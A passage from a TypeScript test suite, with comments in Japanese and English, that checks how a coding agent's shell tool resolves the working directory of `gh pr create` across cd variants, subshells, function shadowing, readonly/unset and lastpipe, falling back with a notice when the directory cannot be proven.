      // 【補足】`command printf` や `sh -c '...'` のような無関係な前置コマンドがあっても、cd 先を推定できることを確認。
      it.each(['command printf ok', "sh -c 'echo ok'"])(
        'keeps an unrelated prefix resolvable: %s',
        async (prefix) => {
          mockCreatedPr(77);
          await runShell(
            `${prefix} && cd /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          await expectAttributedIn(resolved('/test/dir/nested'));
        },
      );

      // 【補足】create の「後」に定義された同名関数 cd() は、create 時点の cd に影響しないので無視することを確認。
      it('ignores a same-named function defined after the create', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --fill; cd() { :; }',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】サブシェル `( ... )` 内の関数定義は外側に影響しないので無視することを確認。
      it('ignores a function scoped to an already-finished subshell', async () => {
        mockCreatedPr(77);
        await runShell(
          '(cd() { :; }) && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】パイプライン中のコマンドはサブシェルで動くため、そこで定義した関数は外側に影響しないことを確認。
      it('ignores a function scoped to a pipeline subshell', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd() { :; } | cat && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】相対パスの cd は起動ディレクトリ（または directory パラメータ）を基準に解決することを確認。
      it('resolves a relative cd against the launch directory', async () => {
        mockCreatedPr(77);
        await runShell('cd nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('resolves a relative cd against the directory param', async () => {
        mockCreatedPr(77);
        await runShell('cd nested && gh pr create --fill', PR_77, 0, {
          directory: '/test/dir/param',
        });
        await expectAttributedIn(resolved('/test/dir/param', 'nested'));
      });

      it('threads a chained cd through intervening commands, a redirect and a trailing pipe', async () => {
        //
        // 日本語
        // qwen-code-x9 障害のコマンド形そのもの: cd が 2 回、間に無関係なコマンド、`>` リダイレクト、
        // create の後に `| tail -5`。文字列ベースで括弧や演算子を走査する方式だと、リダイレクトで諦めてしまう。
        // The qwen-code-x9 incident shape verbatim: two cds, unrelated
        // commands between them, a `>` redirect, and `| tail -5` after the
        // create. A textual paren/operator scan would bail on the redirect.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir && tail -n +3 draft.md > /tmp/body.md && head -3 /tmp/body.md && wc -l /tmp/body.md && cd .qwen/worktrees/deflake && gh pr create --title "test(web-shell): let a retry outlast an abort storm" --body-file /tmp/body.md 2>&1 | tail -5',
          PR_77,
        );
        await expectAttributedIn(
          resolved('/test/dir', '.qwen/worktrees/deflake'),
        );
      });

      it('keeps a quoted title containing parentheses from blocking resolution', async () => {
        // 日本語: qwen-code-x4 障害のコマンド形: タイトルに `fix(managed-agent)` を含む。
        // The qwen-code-x4 incident shape: `fix(managed-agent)` in the title.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/.qwen/worktrees/fix-16712 && gh pr create --repo o/r --base main --head fix/x --title "fix(managed-agent): dedupe the probe case labels" --body-file /tmp/body.md 2>&1 | tail -5',
          PR_77,
        );
        await expectAttributedIn(
          resolved('/test/dir', '.qwen/worktrees/fix-16712'),
        );
      });

      // 【補足】--repo の書き方（引用符・= 形式・ホスト付き・大文字）が違っても、worktree のリポジトリと同一なら
      // worktree 側で判定を続けることを確認。PR 本文中の「--repo」風の文字列はフラグとして扱わないことも確認。
      it.each([
        ["--repo 'o/r'", 'a single-quoted repo flag'],
        ['--repo "o/r"', 'a double-quoted repo flag'],
        ['--repo=o/r', 'an equals-form repo flag'],
        ["--repo='o/r'", 'a single-quoted equals-form repo flag'],
        ['--repo="o/r"', 'a double-quoted equals-form repo flag'],
        ['--repo github.com/o/r', 'a host-qualified repo flag'],
        ['--repo O/R', 'an upper-case repo flag'],
        ['--repo github.com/O/R', 'a host-qualified upper-case repo flag'],
        [
          "--body 'explains --repo someone/else'",
          'a repo-looking flag inside the PR body',
        ],
      ])('keeps %s attribution in the worktree: %s', async (args) => {
        mockCreatedPr(77);
        await runShell(`cd /test/dir/nested && gh pr create ${args}`, PR_77);
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('resolves a quoted cd builtin', async () => {
        //
        // 日本語
        // `"cd"` も Bash では cd 組み込みコマンド（builtin）のまま。引用符付きの名前をそのまま読むと移動を見落とし、
        // 通知なしで両方の呼び出しを起動ディレクトリに帰属させてしまっていた。
        // `"cd"` is still the cd builtin in Bash; reading the raw quoted name
        // dropped the move and attributed both legs to launch with no notice.
        mockCreatedPr(77);
        await runShell('"cd" /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it.each(["$'cd'", 'c"d"', 'c\\d', '\\cd'])(
        'decodes every word encoding of the cd builtin: %s',
        async (prog) => {
          //
          // 日本語
          // ANSI-C クォート（$'...'）、文字列の連結、引用符外のバックスラッシュエスケープは、どれも同じ cd 組み込みコマンド。
          // デコードしない名前は判定をすり抜け、紐付けも通知もなく create を起動ディレクトリに帰属させていた。
          // ANSI-C quoting, concatenation and unquoted backslash escapes are
          // all the same cd builtin; an undecoded name fell through and
          // silently attributed the create to launch with no binding/notice.
          mockCreatedPr(77);
          const result = await runShell(
            `${prog} /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          await expectAttributedIn(resolved('/test/dir/nested'));
          expect(result.llmContent).not.toContain(
            SHELL_PR_BINDING_DIRECTORY_NOTICE,
          );
        },
      );

      // 【補足】ここから「fails closed（安全側に失敗する）」系: 推定できない場合は推測で決めず、
      // 起動ディレクトリへフォールバックして LLM に通知する（expectOpaqueFallback）ことを確認する。
      it('fails closed for an undecodable program name', async () => {
        //
        // 日本語
        // 変数展開されたプログラム名はどの組み込みコマンドにもなり得る（ディレクトリを変えるものも含む）。
        // 走査処理は create を黙って現在のディレクトリに帰属させてはならない。
        // An expanded program name could be any builtin, including a directory
        // changer; the walk must not silently attribute the create to the
        // current directory.
        mockCreatedPr(77);
        const result = await runShell(
          '"$CMD" /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it.each(['/usr/bin/cd', './cd', 'bin/cd', '"/usr/bin/cd"'])(
        'fails closed for an external path-qualified cd: %s',
        async (prog) => {
          //
          // 日本語
          // R1-1: パス付きの cd という名前のプログラムは子プロセスで動く外部実行ファイルであり、このシェルの
          // ディレクトリは動かせない。走査処理はそれに組み込み cd の意味を与えて、create が実行されていない
          // ディレクトリを解決してはならない。
          // R1-1: a path-qualified program named cd is an external executable
          // running in a child; it cannot move this shell, so the walk must not
          // grant it builtin cwd semantics and resolve a directory the create
          // never ran in.
          mockCreatedPr(77);
          const result = await runShell(
            `${prog} /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          expectOpaqueFallback(result);
        },
      );

      it('keeps a short -R flag naming the worktree repo in the worktree', async () => {
        //
        // 日本語
        // R3-1: 推定先ディレクトリ自身のリポジトリを指す -R は、そこで判定を続けなければならない
        // （同一識別ルール）。起動ディレクトリへ向け直してはならない。
        // R3-1: -R naming the derived directory's own repo must keep attributing
        // there (the same-identity rule), not re-point to launch.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create -R o/r --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('fails closed when an explicit repo value cannot be decoded', async () => {
        //
        // 日本語
        // R3-1: `--repo "$R"` は「指定なし」ではなく「証明できない」。推定ディレクトリに黙って帰属させず、
        // 通知付きでフォールバックする。
        // R3-1: `--repo "$R"` is unprovable, not absent — fall back with a notice
        // instead of silently attributing to the derived directory.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested && gh pr create --repo "$R" --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('resolves a path-qualified gh create', async () => {
        //
        // 日本語
        // R3-5: command_name のサニタイザは / と \ を残すので、パス付きの gh も実行条件のチェックに一致する。
        // それが worktree を解決することを固定する。
        // R3-5: the command_name sanitiser keeps / and \ so a path-qualified gh
        // still matches the execution gate; pin that it resolves the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && /usr/bin/gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      // 【補足】ここから: `cd() { :; }` のような「cd を何もしない関数で上書き（shadow）」するケース群。
      // 関数が有効な間の cd はディレクトリを変えないため、関数が確実に消えたか（unset -f）を追跡する必要がある。
      it('lifts a function shadow after unset -f', async () => {
        //
        // 日本語
        // R3-7: `unset -f cd` は組み込みコマンドを復活させるので、後続の cd は再び証明可能になる。
        // 古い上書き状態のままだと、誤って起動ディレクトリにフォールバックしてしまう。
        // R3-7: `unset -f cd` restores the builtin, so the later cd is provable
        // again; a stale shadow would wrongly fall back to launch.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it.each([
        'cd() { :; }; false && unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; true || unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; unset -f cd & cd /test/dir/nested && gh pr create --fill',
      ])(
        'keeps the function shadow when the unset may be skipped: %s',
        async (command) => {
          //
          // 日本語
          // スキップされた（`false &&` / `true ||`）またはバックグラウンド化された（`&`）`unset -f cd` は、
          // 何もしない関数を残したままにするので、後続の cd はシェルを移動させない。上書きを無条件に解除すると、
          // create が実行されていないディレクトリを問い合わせてしまう。上書きを維持し、保守的にフォールバックする。
          // A skipped (`false &&` / `true ||`) or backgrounded (`&`) `unset -f cd`
          // leaves the no-op function installed, so the later cd does NOT move the
          // shell; lifting the shadow unconditionally would query a directory the
          // create never ran in. Keep the shadow and fall back conservatively.
          mockCreatedPr(77);
          const result = await runShell(command, PR_77);
          expectOpaqueFallback(result);
        },
      );

      it.each([
        'cd() { :; }; readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        "cd() { :; }; readonly -f 'cd'; unset -f cd; cd /test/dir/nested && gh pr create --fill",
        'cd() { :; }; declare -r -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; declare -rf cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; typeset -fr cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; if true; then readonly -f cd; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; unset -f cd > /missing-parent/output; cd /test/dir/nested && gh pr create --fill',
        // 日本語: 展開された readonly の対象はデコードできないので readonly 状態は確定せず、上書きは unset の試行後も残るべき。
        // An expanded readonly target cannot be decoded, so the readonly state
        // is unestablished and the shadow must survive the unset attempt.
        'NAME=cd; cd() { :; }; readonly -f "$NAME"; unset -f cd; cd /test/dir/nested && gh pr create --fill',
      ])(
        'keeps the function shadow when the unset cannot provably succeed: %s',
        async (command) => {
          //
          // 日本語
          // readonly な関数は unset できない（`declare -rf` のようなまとめたオプション、`readonly -f 'cd'` のような
          // 引用符付きの対象、現在のシェルの制御構文内での宣言を含む）。また、出力リダイレクトが失敗すると
          // unset 自体が実行されない。これらすべてで何もしない関数が残るので、後続の cd はシェルを移動させない。
          // 実行順序のフラグだけで上書きを解除せず、維持して保守的にフォールバックする。
          // A readonly function cannot be unset (including clustered options
          // like `declare -rf`, quoted targets like `readonly -f 'cd'`, and
          // declarations inside current-shell control flow), and a failed
          // output redirection means the unset never runs; in all of these the
          // no-op function survives, so the later cd does NOT move the shell.
          // Keep the shadow and fall back conservatively instead of clearing it
          // from the execution-order flag alone.
          mockCreatedPr(77);
          const result = await runShell(command, PR_77);
          expectOpaqueFallback(result);
        },
      );

      it('does not leak a pipeline-subshell readonly mark into the parent', async () => {
        //
        // 日本語
        // `readonly -f cd | cat` はパイプラインのサブシェル内でだけ cd を readonly にする。親の関数は変更可能なままなので、
        // 後続の unset は成功し create は worktree で実行される。パイプラインを抜けるときに、
        // readonly 状態も上書き状態と一緒に元に戻さなければならない。
        // `readonly -f cd | cat` marks cd readonly only in the pipeline
        // subshell; the parent function stays mutable, so the later unset
        // succeeds and the create runs in the worktree. The readonly state must
        // be restored with the shadow state when leaving the pipeline.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; readonly -f cd | cat; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('isolates non-final pipeline elements even under lastpipe', async () => {
        //
        // 日本語
        // lastpipe は「最後の」要素だけを現在のシェルで実行する。最初の要素の readonly 指定は依然サブシェル内だけなので、
        // 親の unset は成功し create は worktree で実行される。
        // 【補足】lastpipe は Bash のオプション（shopt -s lastpipe）で、パイプラインの最後のコマンドを
        // サブシェルではなく現在のシェルで実行させる。これにより関数定義などの副作用が親に残るかが変わる。
        // lastpipe runs only the FINAL element in the current shell; the first
        // element's readonly mark is still subshell-only, so the parent unset
        // succeeds and the create runs in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; readonly -f cd | cat; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('keeps the shadow when lastpipe enablement is skipped', async () => {
        //
        // 日本語
        // `false && shopt -s lastpipe` は lastpipe を有効にしないので、パイプ先の `unset -f cd` は子で動き、
        // 何もしない cd 関数が残る。最後の要素に現在のシェルの意味を与えると上書きが解除され、
        // create が実行されていないディレクトリを黙って問い合わせてしまう。
        // `false && shopt -s lastpipe` never enables lastpipe, so the piped
        // `unset -f cd` runs in a child and the no-op cd function survives;
        // granting the final element current-shell semantics would clear the
        // shadow and silently query a directory the create never ran in.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; false && shopt -s lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('lifts the shadow when lastpipe is provably enabled', async () => {
        //
        // 日本語
        // スキップされた有効化のケースの対照実験: 確実な `shopt -s lastpipe` によって最後の `unset -f cd` は
        // このシェルで実行されるので、上書きは解除され create は worktree で解決される。
        // Control for the skipped-enablement case: a guaranteed `shopt -s
        // lastpipe` runs the final `unset -f cd` in this shell, so the shadow is
        // lifted and the create resolves in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('preserves the final-element readonly when lastpipe enablement is uncertain', async () => {
        //
        // 日本語
        // `true && shopt -s lastpipe` は lastpipe を有効にし得る（走査処理は `true` を評価できない）ので、
        // 状態は「無効と証明済み」ではなく「不確定」。最後の `readonly -f cd` はこのシェルで動くかもしれず、
        // 子のみの効果として捨てると上書きが解除され、黙って worktree を問い合わせてしまう。
        // 親への効果の可能性を残し、保守的にフォールバックする。
        // `true && shopt -s lastpipe` may enable lastpipe (the walker cannot
        // evaluate the `true`), so the state is uncertain, not proven off. The
        // final `readonly -f cd` may run in this shell; discarding it as
        // child-only would clear the shadow and silently query the worktree.
        // Keep the possible parent effect and fall back conservatively.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; true && shopt -s lastpipe; true | readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('clears lastpipe on a guaranteed shopt -u', async () => {
        //
        // 日本語
        // `shopt -u lastpipe` は lastpipe が再び無効であることを証明する。そのためパイプ先の unset は子で動き、
        // 何もしない cd が残る。追加のみのフラグ管理だと、最後の要素に現在のシェルの意味を与えて上書きを解除し、
        // 黙って worktree を問い合わせてしまう。
        // `shopt -u lastpipe` proves lastpipe off again; the piped unset then
        // runs in a child and the no-op cd survives. An add-only flag would
        // grant the final element current-shell semantics, lift the shadow and
        // silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; shopt -u lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('invalidates proven-on lastpipe on a conditional shopt -u', async () => {
        //
        // 日本語
        // 確実な有効化の後の `true && shopt -u lastpipe` は lastpipe を無効にし得るので、「有効と証明済み」の状態は
        // 「不確定」にならなければならない。条件付きの無効化を無視すると、パイプ先の unset を親で実行したとみなし、
        // 上書きを解除して黙って worktree を問い合わせてしまう。
        // After a guaranteed enable, `true && shopt -u lastpipe` may disable
        // lastpipe, so the proven-on state must become uncertain. Ignoring the
        // conditional disable would grant the piped unset parent execution,
        // lift the shadow and silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; true && shopt -u lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('keeps proven-off lastpipe off on a conditional shopt -u', async () => {
        //
        // 日本語
        // lastpipe は一度も有効になっていないので、無効化の可能性があっても有効にはならない。状態は「無効と証明済み」のまま。
        // パイプ先の readonly は子のみで、親の unset は成功し create は worktree で解決される。
        // 状態を不確定にすると、子の readonly 指定を残してフォールバックしてしまう。
        // lastpipe was never enabled, so a possible disable cannot turn it on;
        // the state stays proven off. The piped readonly is child-only, the
        // parent unset succeeds and the create resolves in the worktree. Making
        // the state uncertain would keep the child readonly mark and fall back.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -u lastpipe; true && shopt -u lastpipe; true | readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('ignores readonly inside an uncalled function defined in control flow', async () => {
        //
        // 日本語
        // helper は一度も呼ばれないので、休眠中の本体にある `readonly -f cd` は実行されない。unset は成功し、
        // create は worktree で実行される。休眠中の readonly を適用すると上書きを維持してフォールバックしてしまう。
        // helper is never called, so `readonly -f cd` in its dormant body never
        // executes; the unset succeeds and the create runs in the worktree.
        // Applying the dormant readonly would keep the shadow and fall back.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('retains readonly inside a function called in control flow', async () => {
        //
        // 日本語
        // 休眠ケースの対照実験: helper は「呼ばれる」ので、その `readonly -f cd` はこのシェルで実行され、
        // 後続の unset は拒否される。呼ばれた本体をスキップすると、上書きを解除して黙って worktree を問い合わせてしまう。
        // Control for the dormant case: helper IS called, so its `readonly -f
        // cd` executes in this shell and the later unset is rejected; skipping
        // the called body would clear the shadow and silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; helper; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores readonly when the only call site is inside another uncalled function', async () => {
        //
        // 日本語
        // helper も unused も呼ばれない。unused の休眠中の本体にある `helper` 呼び出しは実行可能な呼び出し箇所ではないので、
        // helper の readonly を有効化してはならない。unset は成功し、create は worktree で実行される。
        // Neither helper nor unused is called; the `helper` call inside unused's
        // dormant body is not an executable call site, so it must not activate
        // helper's readonly. The unset succeeds and the create runs in the
        // worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; unused() { helper; }; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('retains readonly when a called wrapper transitively invokes the function', async () => {
        //
        // 日本語
        // 対照実験: wrapper は「呼ばれる」ので、その本体にある `helper` 呼び出しは実行可能な呼び出し箇所。
        // helper の readonly が実行され、unset は拒否される。呼ばれた関数を通じて推移的に（閉包を）展開する必要がある。
        // Control: wrapper IS called, so the `helper` call in its body is an
        // executable call site; helper's readonly executes and the unset is
        // rejected. The closure must expand through called functions.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; wrapper() { helper; }; wrapper; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('retains a lastpipe readonly mark from a pipeline inside control flow', async () => {
        //
        // 日本語
        // lastpipe が有効なとき、if 内の `true | readonly -f cd` の最後の要素は「この」シェルで実行されるので
        // cd は readonly になり、後続の unset は拒否される。この指定を捨てると上書きを解除して黙って worktree を問い合わせてしまう。
        // With lastpipe on, the final element of `true | readonly -f cd` inside
        // the if runs in THIS shell, so cd becomes readonly and the later unset
        // is rejected; dropping the mark would clear the shadow and silently
        // query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; if true; then true | readonly -f cd; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('isolates a non-final lastpipe readonly inside control flow', async () => {
        //
        // 日本語
        // 対照実験: readonly 指定は「最初の」要素（子プロセス）にあるので親には届かない。unset は成功し、
        // create は worktree で解決される。
        // Control: the readonly mark is in the FIRST element (a child), so it
        // does not reach the parent; the unset succeeds and the create resolves
        // in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; if true; then readonly -f cd | true; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('fails closed for a worktree created inside a declaration substitution', async () => {
        //
        // 日本語
        // `export WT="$(git worktree add …)"` はスナップショットより前に worktree を作る。宣言（declaration）の分岐でも
        // サブツリーの worktree 作成ガードを維持し、黙って解決するのではなく不透明（通知付き）として扱わなければならない。
        // `export WT="$(git worktree add …)"` creates the worktree before the
        // snapshot; the declaration arm must keep the subtree worktree guard so
        // this is opaque (with a notice), not silently resolved.
        mockCreatedPr(77);
        const result = await runShell(
          'export WT_CREATED="$(git worktree add /test/dir/new -b fix/w)" && cd /test/dir/new && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not fall back for a child-only cd inside a declaration substitution', async () => {
        //
        // 日本語
        // `export WT_PATH="$(cd … && pwd)"` は cd を子シェルで実行するので親は動かず、後続のリテラルの cd が
        // create のディレクトリを決める。フォールバックを強制すべきなのは worktree の作成（ファイルシステムに残る効果）だけで、
        // 無害な子シェルの cd ではない。
        // `export WT_PATH="$(cd … && pwd)"` runs the cd in a child shell; it
        // cannot move the parent, and the later literal cd determines the create
        // directory. Only worktree creation (a surviving filesystem effect)
        // should force a fallback, not a harmless child cd.
        mockCreatedPr(77);
        await runShell(
          'export WT_PATH="$(cd /test/dir/nested && pwd)" && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('does not fall back for a child-only cd in a bare assignment substitution', async () => {
        //
        // 日本語
        // export ケースの「素の代入」版: `X=$(cd … && pwd)` は cd を子で動かしこのシェルは動かないので、
        // 後続のリテラルの cd が create のディレクトリを決める。子の cd を数えてしまうと、export 表記なら残る紐付けを落としていた。
        // The bare-assignment twin of the export case: `X=$(cd … && pwd)` runs
        // the cd in a child and cannot move this shell, so the later literal cd
        // determines the create directory. Counting the child cd dropped the
        // binding the export spelling keeps.
        mockCreatedPr(77);
        const result = await runShell(
          'X=$(cd /tmp && pwd) && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      // 【補足】ここから: サブシェル内の cd は親シェルを動かさないので、create は起動ディレクトリで確実に実行される、
      // つまり通知なしで起動ディレクトリに紐付けるべきケース群。
      it('does not fall back for a subshell cd on the right of ||', async () => {
        //
        // 日本語
        // 右側の分岐はサブシェルなので、その cd はこのシェルを動かせない。create は確実に起動ディレクトリで動き、
        // 誤ったフォールバック通知は出さない。
        // The right branch is a subshell; its cd cannot move this shell, so the
        // create provably runs at launch with no spurious fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'test -d /nope || (cd /test/dir/elsewhere && make); gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('does not fall back for a non-final lastpipe element cd', async () => {
        //
        // 日本語
        // lastpipe 下では最後の要素だけがこのシェルで動く。要素 0 の cd は子なので、create は確実に起動ディレクトリで動き、通知はない。
        // Under lastpipe only the final element runs in this shell; element 0's
        // cd is a child, so the create provably runs at launch with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          'shopt -s lastpipe; cd /test/dir/nested | cat; gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('binds from launch without a notice when only a subshell cds', async () => {
        //
        // 日本語
        // R3-8: サブシェルの cd はこのシェルに漏れないので、create は確実に起動ディレクトリで動いてそこで紐付く。
        // 「フォールバックした」という誤った通知は出さない。
        // R3-8: a subshell's cd cannot leak to this shell, so the create
        // provably runs at launch and binds there — no false "fell back" notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested && true) && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('surfaces a create inside a moving subshell as a visible fallback', async () => {
        //
        // 日本語
        // S1: `(cd WT && gh pr create)` は create をサブシェルのディレクトリで実行するが、この走査処理はそこへの帰属を行わない。
        // ブレース `{}` や if 本体の兄弟ケースと同様に、黙らずフォールバック通知を出さなければならない。
        // S1: `(cd WT && gh pr create)` runs the create in the subshell's
        // directory, which this walk does not attribute; like the brace/if body
        // siblings it must emit the fallback notice, not stay silent.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested && gh pr create --fill)',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not flag a moving subshell when the create is outside it', async () => {
        //
        // 日本語
        // S1 の対照実験: `(cd WT); gh pr create` — サブシェルの cd は漏れないので、create は確実に起動ディレクトリで動き、
        // 通知なしでそこに紐付く。
        // S1 control: `(cd WT); gh pr create` — the subshell's cd cannot leak,
        // so the create provably runs at launch and binds there with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested); gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('keeps the fallback notice for a create in a subshell nested in control flow', async () => {
        //
        // 日本語
        // create は if 本体内にネストした「移動する」サブシェルの中で、走査処理が帰属させないディレクトリで実行される。
        // 子のみの cd を免除する規則が、既存の目に見えるフォールバック通知を消してはならない。
        // The create runs inside a moving subshell nested in the if body, in a
        // directory the walk does not attribute. The child-only-cd exemption
        // must not remove the existing visible fallback signal.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then (cd /test/dir/nested && gh pr create --fill); fi',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not flag a nested subshell cd when the create is outside it', async () => {
        //
        // 日本語
        // 対照実験: ネストしたサブシェルは cd するだけで、create はその外にあり確実に起動ディレクトリで動くので、誤った通知は出さない。
        // Control: the nested subshell only cds; the create is outside it and
        // provably runs at launch, so no spurious fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then (cd /test/dir/nested); fi; gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('ignores a moving-child create inside an uncalled function in control flow', async () => {
        //
        // 日本語
        // helper は呼ばれないので、休眠中の本体にあるサブシェル内の create は実行されない。実行される create は外側の
        // worktree 内のものだけ。「移動する子」の走査も他の走査と同様に休眠中の本体をスキップし、この正当な紐付けを落としてはならない。
        // helper is never called, so the subshell create in its dormant body
        // does not execute; the sole executed create is the outer one in the
        // worktree. The moving-child scan must skip dormant bodies like the
        // other scans, not drop this valid binding.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then helper() { (cd /test/dir/nested && gh pr create --fill); }; fi; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('flags a moving-child create when the enclosing function is called', async () => {
        //
        // 日本語
        // 対照実験: helper は「呼ばれる」ので、そのサブシェル内の create は移動した子のディレクトリで実行され、フォールバック通知を出さなければならない。
        // Control: helper IS called, so its subshell create executes in the
        // moving child's directory and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then helper() { (cd /test/dir/nested && gh pr create --fill); }; helper; fi; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores a create inside an uncalled function in a subshell', async () => {
        //
        // 日本語
        // 最初のサブシェルは helper を「定義」するだけで、その本体の create は実行されない。実行される create は外側の
        // worktree 内のものだけなので、休眠中の create を数えると誤ってフォールバックし、その紐付けを失う。
        // The first subshell only DEFINES helper; its body's create never runs.
